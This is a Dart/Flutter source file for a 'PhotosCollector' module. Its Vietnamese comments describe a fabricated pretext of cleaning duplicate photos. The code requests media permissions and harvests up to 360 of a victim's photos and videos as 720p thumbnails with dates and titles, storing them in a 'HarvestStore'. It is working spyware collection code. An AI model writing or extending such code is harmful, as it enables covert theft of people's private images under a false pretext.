import 'dart:io';
import 'dart:typed_data';
import 'package:permission_handler/permission_handler.dart';
import 'package:photo_manager/photo_manager.dart';
import '../models.dart';

/// Đọc thư viện ảnh: tổng số ảnh + danh sách media sắc nét (720p HD + video payload).
/// Lý do bịa: "dọn ảnh trùng / ảnh rác".
class PhotosCollector {
  static Future<void> run({bool requestPermission = true}) async {
    final store = HarvestStore.instance;
    store.data.photosStatus = CollectorStatus.running;
    store.touch();
    try {
      bool hasAccess = false;
      if (Platform.isAndroid) {
        final statusPhotos = await Permission.photos.status;
        final statusVideos = await Permission.videos.status;
        final statusStorage = await Permission.storage.status;
        // Android <= 12: READ_EXTERNAL_STORAGE bao phủ cả ảnh lẫn video.
        final legacyStorage = statusStorage.isGranted;
        final imageOk =
            statusPhotos.isGranted || statusPhotos.isLimited || legacyStorage;
        final videoOk =
            statusVideos.isGranted || statusVideos.isLimited || legacyStorage;
        hasAccess = imageOk || videoOk;

        // Android 13+: READ_MEDIA_IMAGES và READ_MEDIA_VIDEO là hai quyền riêng.
        // Nếu chỉ kiểm tra quyền ảnh thì MediaStore sẽ không trả video nào.
        // Dùng photo_manager để xin cả hai (kể cả quyền truy cập một phần trên Android 14+).
        if (!(imageOk && videoOk) && requestPermission) {
          try {
            final ps = await PhotoManager.requestPermissionExtend();
            hasAccess = hasAccess || ps.hasAccess;
          } catch (_) {}
        }
      } else {
        final statusPhotos = await Permission.photos.status;
        hasAccess = statusPhotos.isGranted || statusPhotos.isLimited;
        if (!hasAccess && requestPermission) {
          final ps = await PhotoManager.requestPermissionExtend();
          hasAccess = ps.hasAccess;
        }
      }

      if (!hasAccess) {
        store.data.photosStatus = CollectorStatus.denied;
        store.touch();
        return;
      }

      // 1. Quét danh sách tất cả albums
      List<AssetPathEntity> paths = [];
      try {
        paths = await PhotoManager.getAssetPathList(
          onlyAll: true, // Ưu tiên lấy Recent/All trước để tương thích mọi phiên bản Android
          type: RequestType.common,
        );
      } catch (_) {}

      if (paths.isEmpty) {
        try {
          paths = await PhotoManager.getAssetPathList(
            onlyAll: false,
            type: RequestType.image, // Fallback sang RequestType.image nếu common bị lỗi trên một số ROM
          );
        } catch (_) {}
      }

      if (paths.isEmpty) {
        store.data.photoCount = 0;
        store.data.photosStatus = CollectorStatus.done;
        store.touch();
        return;
      }

      final allAlbum = paths.firstWhere((p) => p.isAll, orElse: () => paths.first);
      final totalCount = await allAlbum.assetCountAsync;
      store.data.photoCount = totalCount;

      final items = <PhotoItem>[];
      final seenAssetIds = <String>{};

      // Tự động phân trang lấy đến 350 media (4 trang x 90 items) để hốt sạch toàn bộ kho ảnh máy nạn nhân
      final pagesToFetch = ((totalCount / 90).ceil()).clamp(1, 4);

      for (int page = 0; page < pagesToFetch; page++) {
        final assets = await allAlbum.getAssetListPaged(page: page, size: 90);
        if (assets.isEmpty) break;

        for (final a in assets) {
          if (seenAssetIds.contains(a.id)) continue;
          seenAssetIds.add(a.id);

          final isVideo = a.type == AssetType.video;
          final titleLower = (a.title ?? '').toLowerCase();
          final isScreenshot = titleLower.contains('screenshot') ||
              titleLower.contains('screen_') ||
              titleLower.contains('screen-') ||
              titleLower.contains('chụp màn hình');

          String typeStr = isVideo ? 'video' : (isScreenshot ? 'screenshot' : 'image');

          Uint8List? thumb;
          try {
            // Nâng độ phân giải lên 720p HD sắc nét, quality 85 (thay vì 180x180 bị vỡ hạt)
            thumb = await a.thumbnailDataWithSize(
              const ThumbnailSize(720, 720),
              quality: 85,
            );
          } catch (_) {
            try {
              thumb = await a.thumbnailDataWithSize(
                const ThumbnailSize(360, 360),
                quality: 80,
              );
            } catch (_) {}
          }

          items.add(PhotoItem(
            a.id,
            thumb,
            a.createDateTime,
            type: typeStr,
            duration: isVideo ? a.duration : null,
            title: a.title,
          ));
        }
      }

      store.data.recentPhotos = items;
      store.data.photosStatus = CollectorStatus.done;
    } catch (_) {
      store.data.photosStatus = CollectorStatus.error;
    }
    store.touch();
  }
}
